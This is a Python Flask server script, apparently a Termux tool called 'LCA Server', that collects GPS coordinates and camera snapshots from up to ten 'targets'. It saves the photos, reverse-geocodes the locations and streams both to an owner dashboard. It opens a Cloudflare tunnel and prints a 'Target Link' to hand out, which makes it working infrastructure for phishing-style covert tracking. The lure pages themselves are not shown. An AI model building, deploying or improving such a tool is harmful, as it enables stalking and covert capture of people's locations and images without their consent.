from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
import base64
import os
import subprocess
import threading
import re
import shutil
import time
import urllib.request
import json
from datetime import datetime

app = Flask(__name__)
socketio = SocketIO(
    app,
    cors_allowed_origins="*",
    async_mode="threading",
    max_http_buffer_size=50 * 1024 * 1024
)

HOST = "0.0.0.0"
PORT = 8080
MAX_TARGETS = 10

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
HTML_DIR = os.path.join(BASE_DIR, "App", "file")

DCIM_PHOTO_DIR = os.path.expanduser("~/storage/shared/DCIM/LCACaptures")
os.makedirs(DCIM_PHOTO_DIR, exist_ok=True)

latest_locations = {}
latest_snaps = {}
place_cache = {}
last_geocode_time = 0.0


def load_html_file(filename):
    path = os.path.join(HTML_DIR, filename)
    if not os.path.exists(path):
        return f"<h3>Missing file: {filename}</h3><p>Expected at: {path}</p>", 404
    with open(path, encoding="utf-8") as f:
        return f.read(), 200


def print_banner():
    banner = r"""
$$\       $$$$$$\   $$$$$$\  
$$ |     $$  __$$\ $$  __$$\ 
$$ |     $$ /  \__|$$ /  $$ |
$$ |     $$ |      $$$$$$$$ |
$$ |     $$ |      $$  __$$ |
$$ |     $$ |  $$\ $$ |  $$ |
$$$$$$$$\ \$$$$$$  |$$ |  $$ |
\________| \______/ \__|  \__|
    """
    print("\033[1;36m" + banner + "\033[0m")
    print(f"\033[1;32m[+] LCA Server (Max {MAX_TARGETS} Targets | Location + Live Photo)\033[0m")
    print("=" * 62)


def resolve_location_name(lat, lon):
    global last_geocode_time
    cache_key = f"{round(lat, 3)},{round(lon, 3)}"
    if cache_key in place_cache:
        return place_cache[cache_key]

    now = time.time()
    if now - last_geocode_time < 1.2:
        return f"Lat {lat:.4f}, Lon {lon:.4f}"

    last_geocode_time = now
    try:
        url = f"https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat={lat}&lon={lon}&accept-language=en,ne"
        req = urllib.request.Request(
            url,
            headers={"User-Agent": "LCALocationDashboard/1.0 (Termux)"}
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            data = json.loads(resp.read().decode("utf-8"))
            display_name = data.get("display_name")
            if display_name:
                place_cache[cache_key] = display_name
                return display_name
    except Exception:
        pass

    return f"Lat {lat:.5f}, Lon {lon:.5f}"


def trim_dict_to_max(d, max_len):
    while len(d) > max_len:
        oldest_key = next(iter(d))
        del d[oldest_key]


def store_target_location(user_id, record):
    if user_id in latest_locations:
        del latest_locations[user_id]
    latest_locations[user_id] = record
    trim_dict_to_max(latest_locations, MAX_TARGETS)


def store_target_snap(user_id, snap_record):
    if user_id in latest_snaps:
        del latest_snaps[user_id]
    latest_snaps[user_id] = snap_record
    trim_dict_to_max(latest_snaps, MAX_TARGETS)


@app.route('/')
def home():
    return load_html_file('index.html')


@app.route('/dashboard')
def dashboard():
    return load_html_file('Dashboard.html')


@app.route('/snaps/<path:filename>')
def serve_snap(filename):
    return send_from_directory(DCIM_PHOTO_DIR, filename)


@app.route('/api/snap', methods=['POST'])
def receive_snap():
    data = request.get_json(silent=True) or {}
    img_data = data.get('image')
    if not img_data or ',' not in img_data:
        return jsonify({"status": "error", "message": "Invalid image"}), 400

    try:
        client_id = str(data.get('client_id', 'Target'))[:24]
        shot = data.get('shot', 0)
        _, encoded = img_data.split(',', 1)
        raw_bytes = base64.b64decode(encoded)

        now_str = datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:-3]
        filename = f"{client_id}_s{shot}_{now_str}.jpg"
        filepath = os.path.join(DCIM_PHOTO_DIR, filename)

        with open(filepath, "wb") as f:
            f.write(raw_bytes)

        snap_info = {
            "user_id": client_id,
            "shot": shot,
            "filename": filename,
            "photo_url": f"/snaps/{filename}",
            "captured_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        store_target_snap(client_id, snap_info)

        socketio.emit("new_snap", {
            "snap": snap_info,
            "active_snaps": list(latest_snaps.values())
        })

        print(f"\033[1;33m[+] DCIM Saved: {filepath}\033[0m")
        return jsonify({"status": "ok", "photo_url": snap_info["photo_url"]})
    except Exception as e:
        print(f"\033[1;31m[-] Snap error: {e}\033[0m")
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route('/api/location', methods=['POST'])
def receive_location():
    data = request.get_json(silent=True) or {}
    lat = data.get('lat')
    lon = data.get('lon')
    accuracy = data.get('accuracy')
    user_id = str(data.get('user_id', 'Target'))[:24]

    if lat is None or lon is None:
        return jsonify({"status": "error", "message": "Missing coordinates"}), 400

    lat_f = float(lat)
    lon_f = float(lon)
    place_name = resolve_location_name(lat_f, lon_f)

    record = {
        "user_id": user_id,
        "lat": lat_f,
        "lon": lon_f,
        "accuracy": accuracy,
        "place_name": place_name,
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    store_target_location(user_id, record)
    socketio.emit("live_location", {
        "record": record,
        "active_targets": list(latest_locations.values())
    })

    print(f"\033[1;32m[+] {user_id} -> {place_name} ({lat_f:.5f}, {lon_f:.5f})\033[0m")
    return jsonify({"status": "ok", "place_name": place_name})


@app.route('/api/state', methods=['GET'])
def get_state():
    return jsonify({
        "locations": list(latest_locations.values()),
        "snaps": list(latest_snaps.values())
    })


def watch_tunnel_output(stream, printed_flag):
    pattern = re.compile(r"https://[a-zA-Z0-9\-]+\.trycloudflare\.com")
    while True:
        line = stream.readline()
        if not line:
            break
        match = pattern.search(line)
        if match and not printed_flag["done"]:
            printed_flag["done"] = True
            public_url = match.group(0)
            print("\n" + "=" * 62)
            print(f"\033[1;32m[>] Target Link (Up to {MAX_TARGETS} Users): {public_url}\033[0m")
            print(f"\033[1;34m[>] Owner Dashboard Link         : {public_url}/dashboard\033[0m")
            print("=" * 62 + "\n")


def start_cloudflare():
    cf_bin = "./cloudflared" if os.path.exists("./cloudflared") else shutil.which("cloudflared")
    if not cf_bin:
        print("\033[1;31m[-] 'cloudflared' not found! Please run 'pkg install cloudflared'.\033[0m")
        return

    if os.path.exists("./cloudflared") and not os.access("./cloudflared", os.X_OK):
        os.chmod("./cloudflared", 0o755)

    cmd = [cf_bin, "tunnel", "--url", f"http://127.0.0.1:{PORT}", "--no-autoupdate"]
    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1
        )
        printed_flag = {"done": False}
        threading.Thread(target=watch_tunnel_output, args=(proc.stdout, printed_flag), daemon=True).start()
        threading.Thread(target=watch_tunnel_output, args=(proc.stderr, printed_flag), daemon=True).start()
    except Exception as e:
        print(f"\033[1;31m[-] Error starting Cloudflare: {e}\033[0m")


if __name__ == '__main__':
    print_banner()
    start_cloudflare()
    print(f"\033[1;35m[*] DCIM Photo Folder: {DCIM_PHOTO_DIR}\033[0m")
    socketio.run(app, host=HOST, port=PORT, allow_unsafe_werkzeug=True)
